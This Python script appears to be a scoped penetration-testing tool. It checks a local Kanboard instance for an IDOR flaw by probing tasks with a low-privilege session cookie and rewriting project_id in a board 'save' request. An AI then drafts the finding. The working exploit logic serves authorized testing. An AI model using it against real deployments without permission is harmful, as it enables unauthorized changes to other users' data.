from urllib.parse import urlparse
import os
import re
import html
import sys
import requests
from dotenv import load_dotenv
from anthropic import Anthropic

TARGET = "http://localhost:8080"
ALLOWED_HOSTS = ["localhost", "127.0.0.1"]
TIMEOUT = 10
TARGET_TASK = 3


def check_scope(target):
    """Refuse to run against anything outside the approved local scope."""
    host = urlparse(target).hostname
    if host not in ALLOWED_HOSTS:
        print(f"[BLOCKED] {host} is not in the allowed scope. Refusing to run.")
        return False
    print(f"[OK] Target in scope: {host}")
    return True


def describe(status):
    """Describe a status code from the code itself, so the summary never claims
    'accepted' or 'forbidden' when the real status says otherwise."""
    if status in (200, 201):
        return f"HTTP {status} (accepted)"
    if status == 403:
        return f"HTTP {status} (forbidden)"
    if status is None:
        return "no response"
    return f"HTTP {status}"


def move_task(cookies, task_id, project_id, column_id, swimlane_id):
    """Perform a board 'save' (move) as the given user. This is the IDOR endpoint."""
    # Reload the board to get a fresh single-use CSRF token.
    board = requests.get(f"{TARGET}/board/1", cookies=cookies, allow_redirects=False, timeout=TIMEOUT)
    match = re.search(r'data-save-url="([^"]+)"', board.text)
    if not match:
        raise RuntimeError("Could not read a save URL from the board. Is the session cookie still valid?")
    save_url = html.unescape(match.group(1))
    save_url = re.sub(r"project_id=\d+", f"project_id={project_id}", save_url)
    payload = {"task_id": task_id, "column_id": column_id, "swimlane_id": swimlane_id, "position": 1}
    headers = {"X-Requested-With": "XMLHttpRequest"}
    resp = requests.post(TARGET + save_url, cookies=cookies, json=payload, headers=headers, allow_redirects=False, timeout=TIMEOUT)
    return resp.status_code


def main():
    if not check_scope(TARGET):
        return 1

    load_dotenv()
    kb_sid = os.getenv("KB_SID")
    if not kb_sid:
        print("[ERROR] KB_SID not found in .env")
        return 1
    cookies = {"KB_SID": kb_sid}

    # --- Recon: probe which tasks the low-privilege user (alice) can read ---
    print("[*] Probing tasks 1-10 as alice...")
    results = []
    for task_id in range(1, 11):
        r = requests.get(f"{TARGET}/task/{task_id}", cookies=cookies, allow_redirects=False, timeout=TIMEOUT)
        match = re.search(r"<title>(.*?)</title>", r.text, re.DOTALL)
        title = match.group(1).strip() if match else "(no title)"
        results.append({"task_id": task_id, "status": r.status_code, "title": title})
        print(f"  task {task_id}: status {r.status_code}, title: {title}")

    read_status = next((row["status"] for row in results if row["task_id"] == TARGET_TASK), None)

    # --- Validation + direction analysis ---
    print(f"\n[!] Exploit: alice moves forbidden task {TARGET_TASK} into Project A...")
    try:
        write_status = move_task(cookies, TARGET_TASK, project_id=1, column_id=1, swimlane_id=1)
        # Direction analysis: can alice write to a project she is NOT a member of? (expected: 403)
        push_status = move_task(cookies, TARGET_TASK, project_id=2, column_id=5, swimlane_id=2)
    except (RuntimeError, requests.RequestException) as e:
        print(f"[ERROR] {e}")
        return 1

    print(f"   Read access to task {TARGET_TASK} (probe): {read_status}")
    print(f"   Write access to task {TARGET_TASK} (move): {write_status}")

    vulnerable = write_status in (200, 201) and read_status == 403
    if vulnerable:
        print(f"[VULNERABLE] IDOR confirmed: task {TARGET_TASK} is read-denied ({read_status}),")
        print(f"             but alice moved it (write accepted, {write_status}).")
    else:
        print("[INFO] No clear IDOR from these results.")
    print(f"[*] Can alice write to Project B? -> status {push_status} (403 = correctly blocked)")

    # --- AI write-up: give the model the raw status codes, not pre-written verdicts ---
    findings_summary = f"""
Target: Kanboard (self-hosted test instance on localhost)
Low-privilege user: alice (member of Project A only)

Automated agent observations (raw HTTP status codes):
- Reading task {TARGET_TASK} as alice: {describe(read_status)}.
- Board 'save' move of task {TARGET_TASK} into alice's own project: {describe(write_status)}.
- Board 'save' of task {TARGET_TASK} into Project B (alice is not a member): {describe(push_status)}.

Script's heuristic verdict: {"IDOR confirmed" if vulnerable else "no clear IDOR"}.
"""

    print("\n[*] Asking Claude to analyze the findings...")
    client = Anthropic()
    response = client.messages.create(
        model="claude-haiku-5-5",
        max_tokens=3000,
        messages=[{
            "role": "user",
            "content": (
                "You are a penetration testing assistant analyzing results from an "
                "automated access-control (IDOR) test against an authorized test instance. "
                "Work only from the HTTP status codes given. Write a concise vulnerability "
                "finding with these sections: Title, Severity, Description, Impact, and "
                "Remediation. If the evidence does not support a finding, say so.\n\n"
                + findings_summary
            ),
        }],
    )
    print("\n===== AI-generated finding =====")
    for block in response.content:
        if block.type == "text":
            print(block.text)
    return 0


if __name__ == "__main__":
    sys.exit(main())
